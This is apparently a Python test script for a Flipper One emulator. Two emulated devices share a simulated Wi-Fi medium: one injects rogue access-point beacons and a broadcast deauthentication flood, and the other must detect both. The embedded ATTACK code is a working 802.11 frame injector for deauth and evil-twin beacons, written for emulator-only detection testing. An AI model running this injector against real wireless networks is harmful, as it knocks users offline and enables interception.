#!/usr/bin/env python3
# Copyright (c) 2026, Kara Zajac
# SPDX-License-Identifier: BSD-3-Clause
"""Two emulated Flipper Ones on one shared air, red against blue: red raises a
rogue access point and floods deauthentications; blue, in monitor mode, flags
both. Nothing passes between them but the air (scripts/wifi_air.py as the
medium) — the headline of POMEGRANATE's M1.

    scripts/wifi_redblue_check.py [--keep] [--out DIR]

It starts two devices with the shared air (`run --wifi-air`, so neither has a
synthetic air of its own — only the medium carries anything), joins them with
one medium (a bare relay), and:
 - blue goes into monitor mode on channel 6;
 - red, from a monitor interface, injects a rogue AP's beacons
   (POMEGRANATE-EVIL on channel 6) and a flood of broadcast
   deauthentications (spoofing a target BSSID);
 - blue hears both through the air: the rogue network's beacon (a BSSID and
   SSID it has no business seeing), and the deauthentication flood.

Needs a Flipper OS build (scripts/fetch_os.py). Standard library only.
"""
import argparse
import base64
import os
import pathlib
import subprocess
import sys
import tempfile
import time

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import smoke_test as st                 # noqa: E402  (Checks, LAUNCHER, ROOT)
from linux_check import Console, sniffed, os_build       # noqa: E402
from wifi_air_check import send_script, sniffing         # noqa: E402

ROOT = st.ROOT
W = "wlx000ce7464f02"                   # the MT7921's interface (both have it)
ROGUE_BSSID = "02:de:ad:be:ef:00"
ROGUE_SSID = "POMEGRANATE-EVIL"
TARGET_BSSID = "02:de:ad:be:ef:11"      # the AP red's deauth flood spoofs

# red's attack, run on its monitor interface in the guest: a rogue AP's
# beacons and a broadcast-deauthentication flood, for the given seconds
ATTACK = r'''
import socket, struct, time, sys
RT = b'\x00\x00\x08\x00\x00\x00\x00\x00'
ROGUE = b'\x02\xde\xad\xbe\xef\x00'
TARGET = b'\x02\xde\xad\xbe\xef\x11'
BC = b'\xff' * 6
RATES = bytes([1, 8, 0x82, 0x84, 0x8b, 0x96, 0x0c, 0x18, 0x30, 0x48])

def hdr(fc, a1, a2, a3, seq):
    return struct.pack('<HH', fc, 0) + a1 + a2 + a3 + \
        struct.pack('<H', (seq & 0xfff) << 4)

def beacon(seq):
    b = hdr(0x0080, BC, ROGUE, ROGUE, seq) + struct.pack('<Q', 0)
    b += struct.pack('<H', 100) + struct.pack('<H', 1)
    b += bytes([0, 16]) + b'POMEGRANATE-EVIL' + RATES + bytes([3, 1, 6])
    return b

def deauth(seq):
    return hdr(0x00c0, BC, TARGET, TARGET, seq) + struct.pack('<H', 7)

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
s.bind(('mon0', 0))
end = time.time() + float(sys.argv[1])
seq = 0
while time.time() < end:
    seq = (seq + 1) & 0xfff
    s.send(RT + beacon(seq))
    s.send(RT + deauth(seq))
    s.send(RT + deauth(seq + 1))
    time.sleep(0.1)
'''

MON = (f"sudo rfkill unblock wifi; sudo nmcli dev set {W} managed no; sudo ip "
       f"link set {W} down; sudo iw phy phy0 interface add mon0 type monitor "
       f"flags control otherbss; sudo ip link set mon0 up; sudo iw dev mon0 "
       f"set channel 6; iw dev mon0 info | grep -o 'type monitor'")


def send_text(con, text, name):
    """write @text into the guest as /tmp/<name>, base64 over the console"""
    blob = base64.b64encode(text.encode()).decode()
    con.run(f"rm -f /tmp/{name}.b64", 30)
    for k in range(0, len(blob), 2000):
        con.run(f"echo {blob[k:k + 2000]} >> /tmp/{name}.b64", 30)
    con.run(f"base64 -d /tmp/{name}.b64 > /tmp/{name}", 30)
    return f"/tmp/{name}"


def start(name):
    d = ROOT / "devices" / name
    if d.exists():
        sys.exit(f"{d} is there already")
    run = [sys.executable, str(st.LAUNCHER), "run", "-n", name, "--detach",
           "--linux", "--wifi-air", "--kernel-args",
           "systemd.mask=serial-getty@flipserial0.service"]
    if subprocess.run(run).returncode:
        sys.exit(f"{name} did not start")
    return d


def main():
    ap = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    ap.add_argument("--keep", action="store_true",
                    help="keep the devices afterwards")
    ap.add_argument("--out", help="where any output goes (default: temp)")
    args = ap.parse_args()
    if os_build() is None:
        sys.exit("no Flipper OS build: run scripts/fetch_os.py")

    check = st.Checks()
    t0 = time.time()
    red, blue = f"red-{os.getpid()}", f"blue-{os.getpid()}"
    dr, db = start(red), start(blue)
    out = pathlib.Path(args.out or tempfile.mkdtemp(prefix="fo-redblue-"))
    out.mkdir(parents=True, exist_ok=True)
    medium = None
    try:
        # one medium between the two Flippers, a bare relay (nothing of its
        # own on the air — only what red and blue put there)
        mlog = open(out / "medium.log", "w")
        medium = subprocess.Popen(
            [sys.executable, str(ROOT / "scripts" / "wifi_air.py"), "-n", red,
             "-n", blue, "--no-beacon", "--no-clients"],
            stdout=mlog, stderr=subprocess.STDOUT)

        cr, cb = Console(dr / "linux.sock"), Console(db / "linux.sock")
        check("both Flipper Ones reach their consoles",
              cr.ready(600) and cb.ready(600))

        # blue watches channel 6; red gets a monitor to inject from
        check("blue is in monitor mode on channel 6",
              (cb.run(MON, 60) or []) == ["type monitor"])
        check("red has a monitor interface to transmit from",
              (cr.run(MON, 60) or []) == ["type monitor"])

        # blue listens, for 12 s (or, on a loaded PC, until 3 s of red's
        # flood); once it does, red attacks for 16 s in the background
        atk = send_text(cr, ATTACK, "attack.py")
        sniff, rep = send_script(cb, "wifi_sniff.py"), "/tmp/redblue-air.txt"
        cb.run(f"(sudo python3 {sniff} mon0 12 {TARGET_BSSID} deauth 150 > "
               f"{rep} 2>&1 &)", 30)
        sniffing(cb, rep)
        cr.run(f"(sudo timeout 40 python3 {atk} 16 >/tmp/atk.log 2>&1 &)", 30)
        st.until(lambda: any(x.startswith("frames ") for x in
                             cb.run(f"cat {rep}", 30) or []), 200, 1)
        heard = sniffed(cb.run(f"cat {rep}", 30) or [])

        check("blue flags red's rogue access point: its beacon "
              f"<{ROGUE_SSID}> (BSSID {ROGUE_BSSID}) on channel 6, which the "
              "air carried from red",
              heard["bss"].get(ROGUE_BSSID) == ROGUE_SSID and
              heard["beacons"].get(ROGUE_BSSID, 0) >= 10 and
              2437 in heard["freq"],
              f"bss={heard.get('bss')} beacons={heard.get('beacons')}")

        deauths = heard["from"].get((TARGET_BSSID, "deauth"), 0)
        check("blue flags red's deauthentication flood: many deauthentication "
              f"frames spoofing {TARGET_BSSID}, over the air",
              deauths >= 20, f"deauths={deauths} from={list(heard['from'])}")
    finally:
        if medium:
            medium.terminate()
        for name in (red, blue):
            subprocess.run([sys.executable, str(st.LAUNCHER), "stop", "-n",
                            name], stdout=subprocess.DEVNULL)
    if not args.keep:
        import shutil
        for d in (dr, db):
            if d.is_dir() and (d.name.startswith("red-") or
                               d.name.startswith("blue-")):
                shutil.rmtree(d)
    print(f"{'PASS' if not check.failed else 'FAIL'}: {check.failed} failed, "
          f"{time.time() - t0:.0f} s")
    return 1 if check.failed else 0


if __name__ == "__main__":
    sys.exit(main())
